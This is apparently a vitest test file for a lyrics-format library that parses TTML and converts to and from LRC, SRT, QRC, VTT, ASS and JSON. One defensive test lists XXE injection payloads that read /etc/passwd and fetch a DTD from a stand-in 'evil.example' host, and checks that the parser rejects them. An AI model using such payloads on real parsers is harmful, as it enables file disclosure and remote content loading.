import { describe, expect, it } from 'vitest';
import {
  convertLyricsToTTML,
  detectLyricsFormat,
  exportToASS,
  exportToJSON,
  exportToLRC,
  exportToSRT,
  exportToVTT,
  lrcToTTML,
  parseTTML,
  parseTTMLTimestamp,
  qrcToTTML,
  serializeComposerTTML,
  srtToTTML,
  transliterateTTML,
} from '../src/lib/index.ts';
import { createDefaultMetadata } from '../src/state/persistence.ts';

const COMPLEX_DUET_TTML = `<?xml version="1.0" encoding="UTF-8"?>
<tt xmlns="http://www.w3.org/ns/ttml" xmlns:ttm="http://www.w3.org/ns/ttml#metadata" xmlns:itunes="http://music.apple.com/lyric-ttml-internal" xml:lang="ar" itunes:timing="Word">
  <head>
    <metadata>
      <ttm:title>Test Duet</ttm:title>
      <ttm:agent type="person" xml:id="v1"><ttm:name type="full">Singer One</ttm:name></ttm:agent>
      <ttm:agent type="person" xml:id="v2"><ttm:name type="full">Singer Two</ttm:name></ttm:agent>
      <ttm:agent type="group" xml:id="v1000"><ttm:name type="full">Choir</ttm:name></ttm:agent>
    </metadata>
  </head>
  <body>
    <div begin="00:01.000" end="00:08.000" itunes:songPart="Chorus">
      <p begin="00:01.000" end="00:04.000" ttm:agent="v1" itunes:key="L1">
        <span begin="00:01.000" end="00:01.500">وال</span><span begin="00:01.500" end="00:02.000">طب</span><span begin="00:02.000" end="00:02.600">لة</span>
        <span begin="00:02.700" end="00:03.400">دخلت</span>
        <span ttm:role="x-bg" begin="00:03.400" end="00:04.000"><span begin="00:03.400" end="00:04.000">(آه)</span></span>
      </p>
      <p begin="00:04.200" end="00:08.000" ttm:agent="v2" itunes:key="L2">
        <span begin="00:04.200" end="00:05.500">قلبي</span>
        <span begin="00:05.600" end="00:08.000">دق</span>
      </p>
    </div>
  </body>
</tt>`;

describe('Heavy TTML Parser, Security, 3-Tier Export & Format Matrix Suite', () => {
  it('blocks XXE DOCTYPE, ENTITY, and parameter entity injection attempts', () => {
    const payloads = [
      '<!DOCTYPE foo><tt xmlns="http://www.w3.org/ns/ttml"><body/></tt>',
      '<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><tt/>',
      '<!ENTITY % p SYSTEM "http://evil.example/dtd"><tt/>',
    ];
    for (const xml of payloads) {
      expect(() => parseTTML(xml)).toThrow();
    }
  });

  it('auto-recovers TTML missing xmlns:itunes or xmlns:ttm declarations', () => {
    const brokenNs = `<tt xmlns="http://www.w3.org/ns/ttml"><body><div><p begin="00:01.000" end="00:03.000" ttm:agent="v1" itunes:key="L1">مرحبا</p></div></body></tt>`;
    const parsed = parseTTML(brokenNs);
    expect(parsed.lines.length).toBe(1);
    expect(parsed.lines[0]!.key).toBe('L1');
  });

  it('parses syllable-split spans, nested x-bg background vocals, and multi-singer agents', () => {
    const parsed = parseTTML(COMPLEX_DUET_TTML);
    expect(parsed.agents.length).toBe(3);
    expect(parsed.lines.length).toBe(2);
    const l1 = parsed.lines[0]!;
    expect(l1.agent).toBe('v1');
    // First word has 3 syllable spans joined with no space
    expect(l1.words[0]!.spans.length).toBe(3);
    expect(l1.words[0]!.arabic).toBe('والطبلة');
    // Background vocal parsed with isBg = true
    expect(l1.words.some((w) => w.isBg)).toBe(true);
  });

  it('parses all TTML timestamp formats accurately (mm:ss.mmm, hh:mm:ss.mmm, ss.ms)', () => {
    expect(parseTTMLTimestamp('00:00.000')).toBe(0);
    expect(parseTTMLTimestamp('01:23.456')).toBeCloseTo(83.456, 3);
    expect(parseTTMLTimestamp('01:02:03.500')).toBeCloseTo(3723.5, 3);
    expect(parseTTMLTimestamp('95.25s')).toBeCloseTo(95.25, 3);
    expect(parseTTMLTimestamp('')).toBeNull();
  });

  it('round-trips Enhanced LRC, standard LRC, SRT, and QRC into valid TTML and exports all formats', () => {
    const elrc = '[ti:Test]\n[ar:Artist]\n[00:01.00] <00:01.00>Hello <00:01.50>world\n[00:03.00] <00:03.00>Second <00:03.80>line\n';
    expect(detectLyricsFormat(elrc, 'song.lrc')).toBe('lrc');
    const ttmlFromLrc = convertLyricsToTTML(elrc, 'song.lrc');
    const res = transliterateTTML(ttmlFromLrc, { language: 'ar' });
    expect(res.processedLines.length).toBe(2);

    const outLrc = exportToLRC(res.processedLines, { title: 'Test', artist: 'Artist' });
    expect(outLrc).toContain('[ti:Test]');
    expect(outLrc).toContain('[00:01.00]');

    const outSrt = exportToSRT(res.processedLines);
    expect(outSrt).toContain('00:00:01,000 -->');
    expect(detectLyricsFormat(outSrt, 'song.srt')).toBe('srt');
    expect(parseTTML(srtToTTML(outSrt)).lines.length).toBe(2);

    const outVtt = exportToVTT(res.processedLines);
    expect(outVtt.startsWith('WEBVTT')).toBe(true);
    expect(outVtt).toContain('00:00:01.000 -->');

    const outAss = exportToASS(res.processedLines, { title: 'Test' });
    expect(outAss).toContain('[V4+ Styles]');
    expect(outAss).toContain('{\\kf');

    const outJson = JSON.parse(exportToJSON(res.processedLines, { title: 'Test' })) as {
      schema: string;
      lines: unknown[];
    };
    expect(outJson.schema).toBe('lyricsflow-ttml-composer/v3');
    expect(outJson.lines.length).toBe(2);

    const qrc = '[1000,2500]Hel(1000,800)lo (1800,700)world(2500,1000)\n[4000,1500]End(4000,1500)\n';
    const parsedQrc = parseTTML(qrcToTTML(qrc));
    expect(parsedQrc.lines.length).toBe(2);
    expect(parsedQrc.lines[0]!.hasSpans).toBe(true);
  });

  it('strictly enforces namespace isolation across strict-apple, amll, and lyricsflow-rich profiles', () => {
    const res = transliterateTTML(COMPLEX_DUET_TTML, { dialect: 'egyptian' });
    const meta = createDefaultMetadata('Test Duet', ['Singer One', 'Singer Two']);
    meta.songwriters = ['Composer A', 'Lyricist B'];
    meta.isrc = 'EG-ABC-26-00001';
    meta.appleMusicId = '123456789';

    const common = {
      lines: res.processedLines,
      agents: res.parsed.agents,
      metadata: meta,
      translations: [{ lang: 'en-US', type: 'subtitle' as const, lines: { L1: 'The drum entered' } }],
      cues: [{ id: 'c1', time: 1.0, label: 'Drop' }],
      notes: [{ id: 'n1', lineKey: 'L1', text: 'Check beat', status: 'needs-review' as const, createdAt: 1 }],
      musicalGrid: { bpm: 122, key: 'D minor', timeSignature: '4/4', offsetSec: 0.1 },
      xmlLang: 'ar',
      translitLang: 'ar-Latn',
    };

    const apple = serializeComposerTTML({ ...common, profile: 'strict-apple' });
    expect(apple).toContain('<songwriter>Composer A</songwriter>');
    expect(apple).toContain('<translation type="subtitle" xml:lang="en-US">');
    expect(apple).not.toContain('amll:meta');
    expect(apple).not.toContain('xmlns:lf');
    expect(() => parseTTML(apple)).not.toThrow();

    const amll = serializeComposerTTML({ ...common, profile: 'amll' });
    expect(amll).toContain('xmlns:amll=');
    expect(amll).toContain('key="appleMusicId" value="123456789"');
    expect(amll).not.toContain('xmlns:lf');
    expect(() => parseTTML(amll)).not.toThrow();

    const rich = serializeComposerTTML({ ...common, profile: 'lyricsflow-rich' });
    expect(rich).toContain('xmlns:lf="https://lyricsflow.dev/ns/ttml"');
    expect(rich).toContain('<lf:musical bpm="122"');
    expect(rich).toContain('<lf:cue time="00:01.000" label="Drop"/>');
    expect(rich).toContain('<lf:note for="L1" status="needs-review">Check beat</lf:note>');
    expect(() => parseTTML(rich)).not.toThrow();
  });

  it('survives malformed LRC with empty lines, metadata tags, and weird timestamps', () => {
    const messyLrc = '\n[by:someone]\n[offset:0]\n[00:00.5] First\n[invalid] ignore\n[01:02.345] Second\n';
    const parsed = parseTTML(lrcToTTML(messyLrc));
    expect(parsed.lines.length).toBe(2);
    expect(parsed.lines[0]!.beginSec).toBeCloseTo(0.5, 2);
    expect(parsed.lines[1]!.beginSec).toBeCloseTo(62.345, 2);
  });
});
